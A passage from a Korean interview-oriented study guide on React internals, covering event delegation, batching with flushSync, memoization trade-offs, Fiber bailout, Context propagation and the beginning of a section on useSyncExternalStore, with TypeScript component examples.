> * **Q. 툴팁 위치 계산에 `useEffect`를 쓰면 왜 화면이 깜빡이고, 그렇다고 모든 Effect를 `useLayoutEffect`로 바꾸면 어떤 장애가 생기나요?**
>   **A.** `useEffect`는 보통 브라우저 페인트 이후 비동기로 실행되어 초기 좌표가 먼저 화면에 그려진 뒤 재계산된 좌표로 이동하며 시각적 깜빡임(CLS)이 생기고, 반대로 일반 작업에 `useLayoutEffect`를 남용하면 실행이 끝날 때까지 페인트가 동기 차단되어 INP 지연과 SSR 환경 경고를 유발합니다.

---

# Part 4. 이벤트 위임, 배칭, 리렌더링 Bailout과 외부 스토어 동기화 (축 4)

## 구획 5. 입력부터 렌더링 건너뛰기(Bailout)와 외부 상태 연결까지의 불변식 (`4.1 → 4.5`)

<a id="synthetic-event-root-delegation"></a>
### `4.1` React 17+ 루트 컨테이너 `SyntheticEvent` 위임과 네이티브 리스너 실행 순서 방어

**인과 도입**
Part 1(`0.2`)에서 수천 개의 DOM 노드에 개별 리스너를 붙이는 대신 상위 컨테이너 한 곳에서 버블링 이벤트를 받아 처리하는 **이벤트 위임(Event Delegation)** 원리를 살펴보았습니다. JSX 코드에서는 `<button onClick={handleClick}>`처럼 각 태그에 직접 함수를 매다는 것처럼 작성하지만, 실제 React 런타임은 이 핸들러들을 개별 DOM 노드에 등록하지 않고 루트 컨테이너에서 일괄 중개합니다. 이 내부 라우팅 경로를 모른 채 `document.addEventListener` 같은 네이티브 DOM API를 섞어 쓰면 이벤트 실행 순서가 뒤집히는 치명적인 버그가 발생합니다.

**내부 동작과 불변식**
React는 브라우저별 이벤트 객체 차이를 정규화하고 Fiber 우선순위(`Lane`)와 연동하기 위해 네이티브 이벤트를 감싼 **`SyntheticEvent`(합성 이벤트)** 시스템을 운영합니다.

1. **루트 컨테이너 단일 위임 (`#root` 격리):**
   `createRoot(container)`로 앱을 마운트할 때 내부 `listenToAllSupportedEvents` 함수가 실행되어, 개별 JSX 노드가 아닌 **마운트 루트 DOM 컨테이너(`#root`)에 지원되는 모든 이벤트의 캡처(Capture) 및 버블(Bubble) 네이티브 리스너를 딱 한 번씩만 등록**합니다(`scroll`, `load` 등 버블링되지 않는 일부 특수 이벤트 제외). 과거 React 16 이하는 최상위 `document`에 이벤트를 위임했기 때문에 한 웹페이지 안에 서로 다른 버전의 React 앱(마이크로 프론트엔드 등)이 공존할 때 한쪽의 `stopPropagation()`이 다른 앱이나 전역 분석 스크립트와 충돌했으나, React 17부터 루트 컨테이너 단위로 격리해 이 문제를 해결했습니다.
2. **Fiber 트리 기반 합성 디스패치와 우선순위 래핑:**
   클릭이나 키 입력 같은 이산 사용자 입력(`DiscreteEvent`) 리스너는 Part 2(`2.4`)에서 배운 최고 우선순위인 **`SyncLane` 래퍼**로 감싸져 등록됩니다. 사용자가 안쪽 `<button>`을 클릭하면 브라우저 네이티브 이벤트가 `#root` 컨테이너에 도달한 시점에 React가 개입하여, 클릭된 타깃 DOM으로부터 루트까지의 **Fiber 조상 경로 배열을 수집**한 뒤 합성 캡처 핸들러(`onClickCapture`)들을 위에서 아래로, 합성 버블 핸들러(`onClick`)들을 아래에서 위로 순차 실행합니다.

**실무 장애 시나리오 & 라이브 코딩 레퍼런스**
실무에서 모달이나 팝오버의 "바깥 영역 클릭 시 닫기"를 구현하거나 서드파티 차트 라이브러리를 연동할 때 **네이티브 버블 리스너와 React `onClick`을 혼용하면 실행 순서 역전 버그**가 터집니다.

브라우저의 실제 이벤트 흐름을 따라가 보면 원인이 명확해집니다.
* 자식 DOM 노드에 직접 `ref.current.addEventListener('click', fn)`으로 건 **네이티브 버블 리스너**는 이벤트가 타깃에서 출발해 `#root`로 올라가는 도중에 **먼저 실행**됩니다.
* 반면 부모·자식의 모든 **React `onClick`(합성 버블 핸들러)**은 네이티브 이벤트가 `#root` 컨테이너까지 완전히 올라온 **뒤에야** 비로소 실행을 시작합니다.
* 따라서 자식 네이티브 버블 리스너 안에서 무심코 `e.stopPropagation()`을 호출해 버리면, 이벤트가 `#root`에 도달하기 전에 끊겨 **그 컴포넌트 트리의 모든 React `onClick`이 통째로 먹통**이 됩니다. 반대로 React `onClick` 안에서 `e.stopPropagation()`을 호출해도 이미 `#root`까지는 도달한 상태이므로, 상위의 `document.addEventListener('click', close)`로 걸어둔 네이티브 닫기 리스너를 막지 못할 수 있습니다.

따라서 외부 클릭 닫기를 구현할 때는 `stopPropagation()`에 의존하지 않고, Part 1(`0.2`)에서 다룬 **`e.composedPath()`**로 클릭 경로 안에 컨테이너 DOM이 포함되어 있는지 직접 판별하는 패턴으로 통일해야 합니다.

```tsx
import { useEffect, useRef, type ReactNode } from 'react';

export interface PopoverProps {
  readonly isOpen: boolean;
  readonly onClose: () => void;
  readonly children: ReactNode;
}

export function Popover({ isOpen, onClose, children }: PopoverProps) {
  const boxRef = useRef<HTMLDivElement | null>(null);

  useEffect(() => {
    if (!isOpen) return;

    const handlePointerDown = (e: PointerEvent) => {
      const boxEl = boxRef.current;
      // stopPropagation 혼용에 의존하지 않고, 이벤트 전달 경로에 팝오버 컨테이너가 없는지 직접 검증
      // (내부 버튼 클릭 직후 조건부 렌더링으로 타깃 DOM이 제거되거나 Shadow DOM이 섞여도 안전함)
      if (boxEl && !e.composedPath().includes(boxEl)) {
        onClose();
      }
    };

    document.addEventListener('pointerdown', handlePointerDown);
    return () => {
      document.removeEventListener('pointerdown', handlePointerDown);
    };
  }, [isOpen, onClose]);

  if (!isOpen) return null;

  return (
    <div ref={boxRef} role="dialog">
      {children}
    </div>
  );
}
```

> **10초 치트시트 (Quick Recall)**
> * **[면접 1문장 핵심 답변]** React 17+는 `document`가 아닌 `createRoot`가 마운트된 루트 DOM 컨테이너에 캡처·버블 리스너를 한 번씩만 위임 등록해 Fiber 트리를 따라 합성 이벤트를 실행하므로, 하위 DOM의 네이티브 리스너와 혼용하면 실행 순서 역전이 발생할 수 있습니다.
> * **[선택 기준 / 트레이드오프]** React 트리 내부 요소 간 전파 제어는 모두 합성 이벤트(`onClick`, `onClickCapture`) 안에서 일관되게 처리하고, 전역 `document` 리스너가 불가피한 바깥 클릭 감지는 `e.composedPath()` 포함 검사로 구현합니다.
> * **[실무·코딩 체크리스트]** 서드파티 DOM 위젯 내부에서 네이티브 `stopPropagation()`을 호출하면 상위 React 이벤트가 죽으므로, 감싸는 래퍼의 캡처 단계(`onPointerDownCapture`)를 활용하거나 경로 검사로 우회합니다.

---

<a id="automatic-batching-flushsync-and-memo"></a>
### `4.2` React 18 Automatic Batching(`flushSync`)과 메모이제이션 손익분기점

**인과 도입**
이벤트가 발생해 핸들러 내부에서 여러 개의 `setState`가 연속으로 호출될 때, 호출될 때마다 매번 리렌더링을 돌리면 심각한 낭비가 발생합니다. React 18이 이 업데이트들을 어떻게 하나로 묶어 처리하는지(Batching)와, 리렌더링 시 값이나 함수를 캐싱하는 메모이제이션 훅(`useMemo`, `useCallback`, `React.memo`)이 언제 이득이고 언제 오히려 독이 되는지 정확한 손익분기점을 짚어야 합니다.

**선행 프리미티브 표면 계약: 3대 메모이제이션 API**
내부 비용을 따지기 전에 TypeScript 개발자가 구별해야 할 세 가지 캐싱 도구의 역할은 다음과 같습니다.
* **`React.memo(Component)` — 컴포넌트 렌더링 스킵 래퍼:** 부모가 리렌더링될 때 자식에게 전달된 모든 `props`를 직전 렌더의 `props`와 얕은 비교(`Object.is`)하여, 하나도 바뀌지 않았으면 자식 컴포넌트 함수 호출 자체를 건너뛰게(Bailout) 감싸는 고차 함수입니다.
* **`useMemo(() => compute(), [deps])` — 계산 결과값 캐싱 Hook:** 의존성 배열(`deps`) 원소가 `Object.is` 기준으로 바뀌지 않는 한 함수를 다시 실행하지 않고 직전 렌더에서 구한 **결과값(배열·객체·숫자)** 참조를 그대로 재사용합니다.
* **`useCallback(fn, [deps])` — 함수 인스턴스 캐싱 Hook:** 컴포넌트가 리렌더링될 때마다 내부에 선언한 함수 객체가 새 메모리 주소로 재할당되는 것을 막고, `deps`가 같으면 **직전 렌더의 함수 참조**를 그대로 반환합니다(`useMemo(() => fn, deps)`와 등가).

**내부 동작과 불변식**
1. **마이크로태스크 기반 Automatic Batching과 `flushSync`:**
   과거 React 17 이하(`ReactDOM.render`)는 React 자신의 합성 이벤트 실행 컨텍스트(`executionContext`) 안에서만 배칭이 동작했기 때문에, `await fetch()` 완료 후나 `setTimeout`, 네이티브 이벤트 리스너 안에서 `setLoading(false); setData(res);`를 연달아 호출하면 동기적으로 2번 리렌더링이 돌았습니다.
   반면 React 18의 `createRoot`는 업데이트 예약을 루트 스케줄러(`ensureRootIsScheduled`)로 일원화했습니다. 이벤트 핸들러든 `Promise.then`(`async/await` 이후)이든 `setTimeout` 내부든 상관없이, **동일 태스크 안에서 발생한 모든 `setState`의 `Lane` 비트를 차곡차곡 합산해 두었다가 Part 1(`0.3`)에서 배운 태스크 끝자락의 마이크로태스크(Microtask) 시점에 단 1회의 리렌더 패스로 일괄 처리**합니다.
   단, 새 채팅 메시지를 상태에 추가한 **직후 다음 줄에서 곧바로 갱신된 DOM의 스크롤 높이를 읽어야 하는 예외 상황**에서는 마이크로태스크까지 기다리면 옛날 DOM 높이만 읽히므로, `react-dom`의 **`flushSync(() => { setState(...); })`**로 감싸 그 즉시 동기 Commit까지 강제 완료시킬 수 있습니다.

2. **`useMemo` / `useCallback` 남용의 역효과 구조:**
   "모든 변수와 함수를 전부 `useMemo`와 `useCallback`으로 감싸면 무조건 빨라지지 않을까?"라는 오해는 기술 면접 단골 함정입니다. 메모이제이션 Hook을 하나 호출할 때마다 (1) Part 3(`3.2`)의 `Fiber.memoizedState` 연결 리스트에 추가 노드가 생성되고, (2) 매 렌더마다 의존성 배열을 순회하며 `Object.is` 비교 연산을 수행하며, (3) 이전 클로저 스냅샷과 이전 결과값을 메모리에 계속 붙잡아 가비지 컬렉션(GC) 해제를 방해합니다.
   특히 **하위 컴포넌트가 `React.memo`로 감싸져 있지 않다면 부모가 리렌더링될 때 자식 함수도 무조건 다시 호출되므로, 부모에서 `onClick` 함수를 `useCallback`으로 아무리 감싸서 넘겨도 렌더링 절감 효과는 정확히 `0`이고 비교·메모리 비용만 순손실로 남습니다**.

따라서 `useMemo`와 `useCallback`은 다음 **3가지 조건 중 최소 하나에 해당할 때만** 선별 적용합니다.
1. 데이터 크기가 큰 배열 정렬·집계 등 **`O(N)` 이상의 고비용 파생 계산** 결과를 재사용할 때 (`useMemo`)
2. **`React.memo`로 감싸진 자식 컴포넌트**에 객체·배열·함수 참조 prop을 전달해 자식의 Bailout 조건을 성립시킬 때
3. 다른 **`useEffect` 등의 의존성 배열(`deps`)에 들어가는 객체·함수 참조를 고정**해 불필요한 이펙트 재실행(재구독)을 막을 때

**실무 장애 시나리오 & 라이브 코딩 레퍼런스**
채팅 입력창에서 메시지를 전송할 때 일반 비동기 상태 변경은 자동 배칭에 맡기되, 내가 보낸 메시지가 추가된 즉시 바닥으로 스크롤을 내려야 하는 경우에는 `flushSync`로 DOM 반영 시점을 당겨 읽고, 무거운 목록 아이템만 `React.memo` + `useCallback` 쌍으로 보호합니다.

```tsx
import { memo, useCallback, useRef, useState } from 'react';
import { flushSync } from 'react-dom';

export interface ChatMessage {
  readonly id: string;
  readonly text: string;
}

// React.memo로 감싸진 자식: message와 onDelete의 메모리 주소(Object.is)가 같으면 리렌더 스킵!
const MessageItem = memo(function MessageItem({
  message,
  onDelete,
}: {
  readonly message: ChatMessage;
  readonly onDelete: (id: string) => void;
}) {
  return (
    <li>
      <span>{message.text}</span>
      <button type="button" onClick={() => onDelete(message.id)}>삭제</button>
    </li>
  );
});

export function ChatRoom() {
  const [messages, setMessages] = useState<readonly ChatMessage[]>([]);
  const [draft, setDraft] = useState('');
  const listRef = useRef<HTMLUListElement | null>(null);

  // 정당한 useCallback 사용: React.memo로 감싸진 MessageItem의 props 참조를 고정함
  // (함수형 업데이터 prev를 써서 의존성 배열을 []로 비웠으므로 draft 타이핑 중에도 함수 주소 불변)
  const handleDelete = useCallback((targetId: string) => {
    setMessages((prev) => prev.filter((msg) => msg.id !== targetId));
  }, []);

  async function handleSend() {
    if (!draft.trim()) return;
    const saved = await fetch('/api/messages', {
      method: 'POST',
      body: JSON.stringify({ text: draft }),
    }).then((r) => r.json() as Promise<ChatMessage>);

    // 기본 동작이라면 await 이후에도 두 setState는 마이크로태스크에서 자동 1회 배칭됨.
    // 단, 여기서는 새 <li>가 실제 DOM에 추가된 직후의 scrollHeight를 즉시 읽어야 하므로 flushSync 사용!
    flushSync(() => {
      setMessages((prev) => [...prev, saved]);
      setDraft('');
    });

    // flushSync 덕분에 이미 Commit 완료된 최신 DOM 높이를 정확히 읽어 최하단 스크롤 이동
    const listEl = listRef.current;
    if (listEl) {
      listEl.scrollTop = listEl.scrollHeight;
    }
  }

  return (
    <section>
      <ul ref={listRef} style={{ height: 320, overflowY: 'auto' }}>
        {messages.map((msg) => (
          <MessageItem key={msg.id} message={msg} onDelete={handleDelete} />
        ))}
      </ul>
      {/* draft가 바뀔 때마다 ChatRoom은 리렌더되지만, 기존 MessageItem들은 전부 Bailout됨 */}
      <input value={draft} onChange={(e) => setDraft(e.target.value)} />
      <button type="button" onClick={handleSend}>전송</button>
    </section>
  );
}
```

> **10초 치트시트 (Quick Recall)**
> * **[면접 1문장 핵심 답변]** React 18은 `Promise`·`setTimeout`·이벤트 내부의 연속 `setState`를 마이크로태스크 끝에서 단일 렌더 패스로 자동 병합하며, `useMemo`/`useCallback`은 고비용 계산·`React.memo` 자식 Bailout·의존성 배열 참조 고정 세 경우에만 이득이 있고 단순 핸들러에 남발하면 비교 및 메모리 비용만 증가합니다.
> * **[선택 기준 / 트레이드오프]** 일반적인 상태 업데이트는 100% 자동 배칭에 맡기고, 상태 변경 직후 다음 줄에서 즉시 갱신된 DOM 크기·스크롤을 읽어야 할 때만 예외적으로 `flushSync`를 씁니다(남발 시 타임 슬라이싱과 배칭 이점 상실).
> * **[실무·코딩 체크리스트]** 자식 컴포넌트에 `React.memo`가 없는데 부모에서 단독으로 쓴 인라인 `useCallback`은 아무 최적화 효과가 없는 죽은 코드이므로 제거하거나 자식 `memo`와 세트로 구성합니다.

---

<a id="fiber-bailout-conditions-and-children-slot"></a>
### `4.3` 브리지: Fiber Bailout(리렌더링 건너뛰기) 성립 3조건 + 1분기와 `children` 슬롯 원리

**인과 도입**
방금 `4.2`에서 `React.memo`를 쓰면 리렌더링을 건너뛴다(Bailout)고 했고, 뒤이을 `4.4`에서는 "`Context`가 바뀌면 중간의 `React.memo`를 뚫고 지나간다"거나 "`children`으로 넘기면 `React.memo` 없이도 리렌더링을 피한다"는 현상이 등장합니다. 겉보기에 제각각인 최적화 기법처럼 보이지만, 실제로는 모두 Fiber WorkLoop의 `beginWork` 초입에 있는 **단 하나의 조기 탈출(Bailout) 판정문**에서 파생되는 현상들입니다.

**내부 동작과 불변식**
부모 Fiber가 리렌더링되어 자식 Fiber의 `beginWork(current, workInProgress, renderLanes)`에 진입했을 때, React가 해당 자식 컴포넌트 함수를 호출하지 않고 기존 결과를 그대로 재사용(Bailout)하려면 **다음 3가지 전제 조건을 모두 만족**한 뒤 후속 분기(서브트리 탐색 여부)를 타야 합니다. (실제 `beginWork`는 `oldProps !== newProps`·Context 변경 여부를 먼저 보고, 이어서 `includesSomeLane`으로 대기 작업을 판정하는 구조입니다. 아래 정리는 이를 이해하기 쉽게 재구성한 모델입니다.)

1. **조건 1 — `Props` 동일성 (`oldProps === newProps` 또는 `React.memo` 얕은 비교 통과):**
   * **기본 동작(참조 일치):** `React.memo`를 쓰지 않은 일반 컴포넌트라도 `workInProgress.pendingProps === current.memoizedProps`(두 `props` 객체의 **메모리 주소 자체가 완전히 동일**)이면 1차 관문을 통과합니다. 부모 컴포넌트가 자기 내부에서 `<Child a={1} />` JSX를 직접 실행하면 매번 새 `props` 객체(`{ a: 1 }`)가 생성되어 주소가 달라지므로 1차 관문에 실패하지만, 부모 바깥에서 이미 만들어진 `ReactElement`를 **`children` prop으로 주입받아 그대로 반환**하면 `oldProps === newProps`가 성립해 `React.memo` 없이도 관문을 통과합니다.
   * **`React.memo` 래핑 시:** `props` 객체 주소가 달라도 각 프로퍼티(`oldProps[k]`, `newProps[k]`)를 `Object.is`로 얕은 비교해 모두 같으면 통과시켜 줍니다.
2. **조건 2 — 구독 중인 `Context` 미변경:** 해당 Fiber가 읽고 있는 Context 값이 이번 렌더에서 변경되지 않았어야 합니다.
3. **조건 3 — 자기 자신의 업데이트 없음 (`!includesSomeLane(workInProgress.lanes, renderLanes)`):** 이 자식 컴포넌트 스스로가 `setState` 등을 호출해 예약해 둔 대기 작업(`lanes`)이 없어야 합니다.
4. **후속 분기 — 하위 서브트리 탐색 여부 (`childLanes` 검사, 조건이라기보다 Bailout 이후의 분기):**
   위 1~3번을 모두 통과하면 **현재 컴포넌트 함수의 재실행은 확정적으로 건너뜁니다(Self Bailout)**. 이어서 React는 마지막으로 `includesSomeLane(workInProgress.childLanes, renderLanes)`를 확인합니다.
   * **`childLanes`에도 해당 우선순위 비트가 없으면:** 이 자식 아래쪽 후손 어디에도 할 일이 없다는 뜻이므로 **서브트리 전체 순회를 그 자리에서 즉시 종료(`return null`)**합니다 — 최고의 `O(1)` 단락 평가입니다.
   * **`childLanes`에 비트가 켜져 있으면:** 나는 다시 실행할 필요가 없지만 내 손자 어딘가에 `setState`나 `Context` 구독자가 있다는 뜻이므로, 내 함수 실행은 건너뛴 채 자식 포인터만 복제(`cloneChildFibers`)하여 아래쪽으로 탐색을 계속 이어갑니다.

**실무 장애 시나리오 & 라이브 코딩 레퍼런스**
실무에서 스크롤 위치나 모달 열림 같은 자주 변하는 상태를 최상위 컴포넌트 `App`에 직접 두면, 상태가 바뀔 때마다 `App` 내부에서 직접 작성한 `<HeavyChart/>` JSX가 매번 새 `props` 객체를 만들어내어 하위 트리 전체가 강제 리렌더링됩니다. 이때 자주 변하는 상태만 래퍼 컴포넌트로 격리하고 무거운 트리는 `children` 슬롯으로 넘기면 `oldProps === newProps` 불변식이 작동해 `React.memo` 하나 없이도 참조 동일성 검사로 불필요한 리렌더링이 건너뛰어집니다.

```tsx
import { useState, type ReactNode } from 'react';

// 안티패턴: 스크롤/호버처럼 고빈도로 변하는 state와 무거운 자식이 한 함수 안에 동거함
export function SlowDashboardLayout() {
  const [scrollY, setScrollY] = useState(0);
  return (
    <div onScroll={(e) => setScrollY(e.currentTarget.scrollTop)}>
      <header>현재 스크롤: {scrollY}px</header>
      {/* 매 스크롤마다 _jsx(HeavyAnalyticsGrid, {})가 실행되어 새 props 객체가 할당됨 -> Bailout 실패! */}
      <HeavyAnalyticsGrid />
    </div>
  );
}

// 정석: 고빈도 state를 별도 Shell 컴포넌트로 가두고, 무거운 트리는 외부에서 children으로 주입
function ScrollTrackingShell({ children }: { readonly children: ReactNode }) {
  const [scrollY, setScrollY] = useState(0);
  return (
    <div onScroll={(e) => setScrollY(e.currentTarget.scrollTop)}>
      <header>현재 스크롤: {scrollY}px</header>
      {/* ScrollTrackingShell이 리렌더되어도 외부에서 받은 children(ReactElement) 참조는 불변!
          따라서 HeavyAnalyticsGrid에서 oldProps === newProps가 성립해 즉시 Bailout됨 */}
      {children}
    </div>
  );
}

export function FastDashboardLayout() {
  return (
    <ScrollTrackingShell>
      <HeavyAnalyticsGrid />
    </ScrollTrackingShell>
  );
}

function HeavyAnalyticsGrid() {
  return <main>수천 개 셀을 가진 분석 그리드</main>;
}
```

> **10초 치트시트 (Quick Recall)**
> * **[면접 1문장 핵심 답변]** Fiber Bailout은 (1) `props` 동일성, (2) Context 미변경, (3) 자신의 `lanes` 비어 있음 세 조건이 모두 충족될 때 컴포넌트 재실행을 건너뛰며, 추가로 `childLanes`까지 비어 있으면 하위 서브트리 탐색 전체를 `O(1)`에 종료합니다.
> * **[선택 기준 / 트레이드오프]** 리렌더링 병목이 생기면 무조건 `React.memo`부터 씌우기보다 먼저 상태 위치 내리기(State Colocation)나 `children` 슬롯 분리로 `oldProps === newProps` 기본 Bailout을 달성하는 것이 코드 복잡도와 비교 비용 모두에서 우월합니다.
> * **[실무·코딩 체크리스트]** 내가 `React.memo`로 감싸져 있어도 내 아래 후손이 상태를 바꾸면 `childLanes` 경로를 따라 포인터 복제는 일어나되 내 컴포넌트 함수 본문은 재실행되지 않습니다.

---

<a id="context-propagation-and-state-dispatch-split"></a>
### `4.4` `Context` 표면 계약, `propagateContextChange` 관통 원리, 상태·디스패치 분할 패턴

**인과 도입**
테마 설정, 로그인 유저 정보, 모달 제어 함수처럼 트리 깊숙한 여러 컴포넌트가 공통으로 써야 하는 데이터를 매번 중간 컴포넌트들의 `Props`로 일일이 거쳐 내려보내면(Prop Drilling) 유지보수가 마비됩니다. 이를 해결하기 위해 트리 상단에서 하단 구독자로 데이터를 직통 공급하는 통로가 **React Context**인데, 잘못 설계하면 직전 `4.3`에서 세운 `React.memo` 방어벽을 전부 뚫고 앱 전체에 리렌더링 폭탄을 일으킵니다.

**선행 프리미티브 표면 계약: `createContext`와 `useContext`**
Context는 생성, 공급, 소비의 3단계로 사용합니다.
1. **`const MyCtx = createContext<T>(defaultValue)`:** 모듈 최상단에서 데이터를 담을 Context 채널 객체를 생성합니다(`defaultValue`는 상위에 `Provider`가 아예 없을 때만 쓰이는 폴백 값입니다).
2. **`<MyCtx.Provider value="{currentValue}">{children}</MyCtx.Provider>`:** 하위 트리에 실제 값(`value`)을 방송하는 공급자 경계입니다.
3. **`const value = useContext(MyCtx)`:** 하위 어디서든 가장 가까운 상위 `Provider`의 현재 `value`를 읽고, 그 값이 바뀔 때마다 자동으로 리렌더링되도록 구독을 등록하는 Hook입니다.

**내부 동작과 불변식**
질문의 핵심은 **"중간 컴포넌트가 `React.memo`로 감싸져 Bailout되었는데도, 어떻게 그 아래의 `useContext` 소비자가 빠짐없이 깨어나는가?"**입니다. 이는 `4.3`의 `dependencies`와 `childLanes` 메커니즘으로 정확히 설명됩니다.

1. **구독 등록 (`readContext`):** 컴포넌트가 렌더링 도중 `useContext(Ctx)`를 호출하면, 내부 `readContext` 함수가 현재 `workInProgress.dependencies` 연결 리스트에 `Ctx` 항목을 매달아 "이 Fiber는 `Ctx`에 의존한다"고 기록합니다.
2. **하향 전파와 조상 경로 마킹 (`propagateContextChange`):** 이후 상위 `Provider`가 리렌더링될 때 React는 이전 `value`와 새 `value`를 `Object.is(oldValue, newValue)`로 비교합니다. 만약 `false`(값이 바뀜)라면, `propagateContextChange`가 `Provider` 아래 서브트리 전체를 순회하며 `dependencies` 목록에 해당 `Ctx`를 가진 모든 소비자 Fiber를 찾아 그 노드의 `lanes`에 현재 `renderLanes` 비트를 직접 꽂아 넣습니다. 동시에 그 소비자로부터 상위 `Provider`까지 거슬러 올라가는 모든 부모 경로(`scheduleWorkOnParentPath`)의 **`childLanes`에도 업데이트 비트를 전부 켜 둡니다**.
3. **`React.memo` 관통:** 덕분에 중간에 끼어 있는 부모 컴포넌트가 `React.memo`로 자기 자신의 실행을 건너뛰더라도(Bailout), React는 켜져 있는 `childLanes` 이정표를 보고 멈추지 않고 아래로 계속 내려가 마침내 소비자 컴포넌트를 강제 리렌더링시킵니다.

**실무 장애 시나리오 & 라이브 코딩 레퍼런스**
실무에서 가장 흔한 성능 참사는 `<AppContext.Provider value={{ user, theme, isModalOpen, setModalOpen }}>`처럼 **거의 안 바뀌는 정적 상태(`user`, `theme`)와 초당 수시로 바뀌는 상태(`isModalOpen`)를 하나의 인라인 객체로 묶어 단일 Context에 넣는 것**입니다.
* 첫째, `Provider`를 감싼 부모가 리렌더링될 때마다 `{ user, ... }` 객체 리터럴이 매번 새 메모리 주소로 생성되어 `Object.is(oldValue, newValue)`가 무조건 `false`가 됩니다.
* 둘째, `isModalOpen` 불리언 하나만 토글되어도 객체 참조 전체가 바뀌므로 `isModalOpen`은 쓰지도 않고 `user.name`만 읽고 있던 **화면 내 수십 개의 헤더·사이드바·댓글 아바타 컴포넌트가 중간의 `React.memo`를 뚫고 일제히 강제 리렌더링**됩니다.

이를 차단하는 실무·면접 표준 아키텍처는 다음 **2단 방어 기법**의 결합입니다.
1. **변경 빈도 및 읽기/쓰기 역할별 Context 분리:** 자주 변하는 상태(`ModalContext`)와 정적인 상태(`AuthContext`)를 물리적으로 다른 Context로 쪼개고, 나아가 **값을 읽는 `StateContext`와 값을 바꾸기만 하는 `DispatchContext`를 분리**합니다(버튼만 누르는 컴포넌트는 `DispatchContext`만 구독하므로 상태 숫자가 바뀌어도 절대 리렌더링되지 않음).
2. **Provider 래퍼의 `children` 슬롯 주입:** `4.3`의 원리대로 `Provider` 상태를 관리하는 래퍼 컴포넌트가 하위 트리를 `children` prop으로 받아 감싸면, Context를 구독하지 않는 일반 자식들은 `oldProps.children === newProps.children`으로 즉시 Bailout됩니다.

```tsx
import { createContext, useCallback, useContext, useState, type ReactNode } from 'react';

// 1. 읽기 전용 상태(State)와 변경 함수(Dispatch)를 별도 Context 채널로 물리적 분리
const CountStateContext = createContext<number | null>(null);
const CountDispatchContext = createContext<(() => void) | null>(null);

// 2. Provider 래퍼에서 하위 트리를 children 슬롯으로 주입받아 비구독 자식의 Bailout 보장
export function CountProvider({ children }: { readonly children: ReactNode }) {
  const [count, setCount] = useState(0);

  // 함수 참조 고정 -> CountDispatchContext의 value 주소는 마운트부터 언마운트까지 영구 불변!
  const increment = useCallback(() => {
    setCount((prev) => prev + 1);
  }, []);

  return (
    <CountDispatchContext.Provider value={increment}>
      <CountStateContext.Provider value={count}>
        {children}
      </CountStateContext.Provider>
    </CountDispatchContext.Provider>
  );
}

// 실무 안전 장치: Provider 누락 시 명확한 에러를 던지는 커스텀 소비 Hook
export function useCountValue(): number {
  const value = useContext(CountStateContext);
  if (value === null) throw new Error('useCountValue must be used within CountProvider');
  return value;
}

export function useIncrement(): () => void {
  const dispatch = useContext(CountDispatchContext);
  if (dispatch === null) throw new Error('useIncrement must be used within CountProvider');
  return dispatch;
}

// 이 버튼은 DispatchContext만 구독하므로 count가 100번 바뀌어도 리렌더링 0회!
export function IncrementTriggerButton() {
  const increment = useIncrement();
  return <button type="button" onClick={increment}>카운트 +1</button>;
}
```

> **10초 치트시트 (Quick Recall)**
> * **[면접 1문장 핵심 답변]** `Provider`의 `value`가 `Object.is` 기준으로 바뀌면 `propagateContextChange`가 하위 트리를 훑어 해당 Context를 구독(`dependencies`)한 모든 Fiber와 조상 경로의 `childLanes`에 업데이트 비트를 마킹하므로 중간의 `React.memo`를 건너뛰고 구독자 리렌더링이 강제됩니다.
> * **[선택 기준 / 트레이드오프]** Context 자체에는 "객체 안의 특정 필드 하나만 선택 구독(Selector)"하는 내장 기능이 없으므로, 변경 빈도가 다른 데이터와 읽기(State)/쓰기(Dispatch) 채널은 처음부터 별도의 Context로 쪼개서 설계해야 합니다.
> * **[실무·코딩 체크리스트]** 불가피하게 객체 하나를 `Provider`의 `value`로 내려야 한다면 반드시 `useMemo(() => ({ user, logout }), [user, logout])`로 감싸 부모의 무관한 리렌더 시 참조가 흔들리지 않게 방어합니다.

---

<a id="concurrent-tearing-usesyncexternalstore"></a>
### `4.5` 동시성 Tearing과 `useSyncExternalStore` 스냅샷 Bailout · `aria-current` 분리

**인과 도입**
지금까지는 React 내부(`useState`, `Context`)가 관리하는 상태만 다뤘습니다. 그러나 브라우저 URL 라우터(`window.location`), `localStorage`, 미디어 쿼리, 혹은 Zustand/TanStack Store처럼 **React 트리 바깥에 존재하는 외부 가변 저장소(External Store)**를 React 18의 동시성 렌더링(Time Slicing) 환경에서 그냥 읽으면 화면 위아래가 서로 다른 값을 그리는 **Tearing(화면 찢어짐)** 현상이 발생합니다. 이를 방어하는 표준 브리지 Hook인 **`useSyncExternalStore`**의 스냅샷 불변식과 실전 라우터 링크 최적화 패턴을 해부합니다.

**선행 브리지: 동시성 Tearing 발생 메커니즘과 `useSyncExternalStore`**
Part 2(`2.1`, `2.4`)에서 `startTransition` 렌더링은 5ms 단위로 멈추며 브라우저에 스레드를 양보한다고 했습니다.
1. `t = 0ms`: 전환 렌더링이 시작되어 상단 `<HeaderTheme/>` 컴포넌트가 외부 변수 `externalStore.theme`을 읽어 `'light'`로 계산했습니다.
2. `t = 5ms`: 예산 소진으로 React가 메인 스레드를 잠깐 양보한 사이, 사용자의 클릭이나 소켓 이벤트가 실행되어 외부 변수 `externalStore.theme = 'dark'`로 직접 바뀌었습니다.
3. `t = 6ms`: 멈췄던 렌더링이 재개되어 하단 `<FooterTheme/>`이 같은 외부 변수를 읽으면 `'dark'`가 나옵니다.
4. Commit 완료: **한 화면 프레임 안에서 헤더는 라이트 모드인데 푸터는 다크 모드인 시각적 불일치(Tearing)**가 그대로 커밋됩니다.

이를 해결하기 위해 React 18이 도입한 공식 Hook이 **`useSyncExternalStore(subscribe, getSnapshot, getServerSnapshot?)`**입니다.
* **`subscribe(onStoreChange)`:** 외부 스토어에 변경 리스너를 등록하고 해제(unsubscribe) 함수를 반환합니다.
* **`getSnapshot()`:** 현재 시점의 스토어 데이터 스냅샷을 동기적으로 읽어 반환합니다. 동시성 렌더링 도중 외부 스토어가 변해 스냅샷 불일치가 감지되면 React는 즉시 동기 모드로 전환해 전체 트리가 동일한 스냅샷으로 일관되게 그려지도록 강제합니다.
* **`getServerSnapshot()`:**(선택) 뒤이을 Part 5의 서버 렌더링(SSR) 및 Hydration 초기 패스에서 읽을 서버 기준 스냅샷 함수입니다.

**내부 동작과 불변식**
`useSyncExternalStore`를 실무와 라이브 코딩에서 쓸 때 절대 어기면 안 되는 **스냅샷 참조 안정성(`Object.is`) 불변식**과 **계층형 접근성 분리 원칙**이 있습니다.

1. **`getSnapshot`의 `Object.is` 캐싱 불변식:**
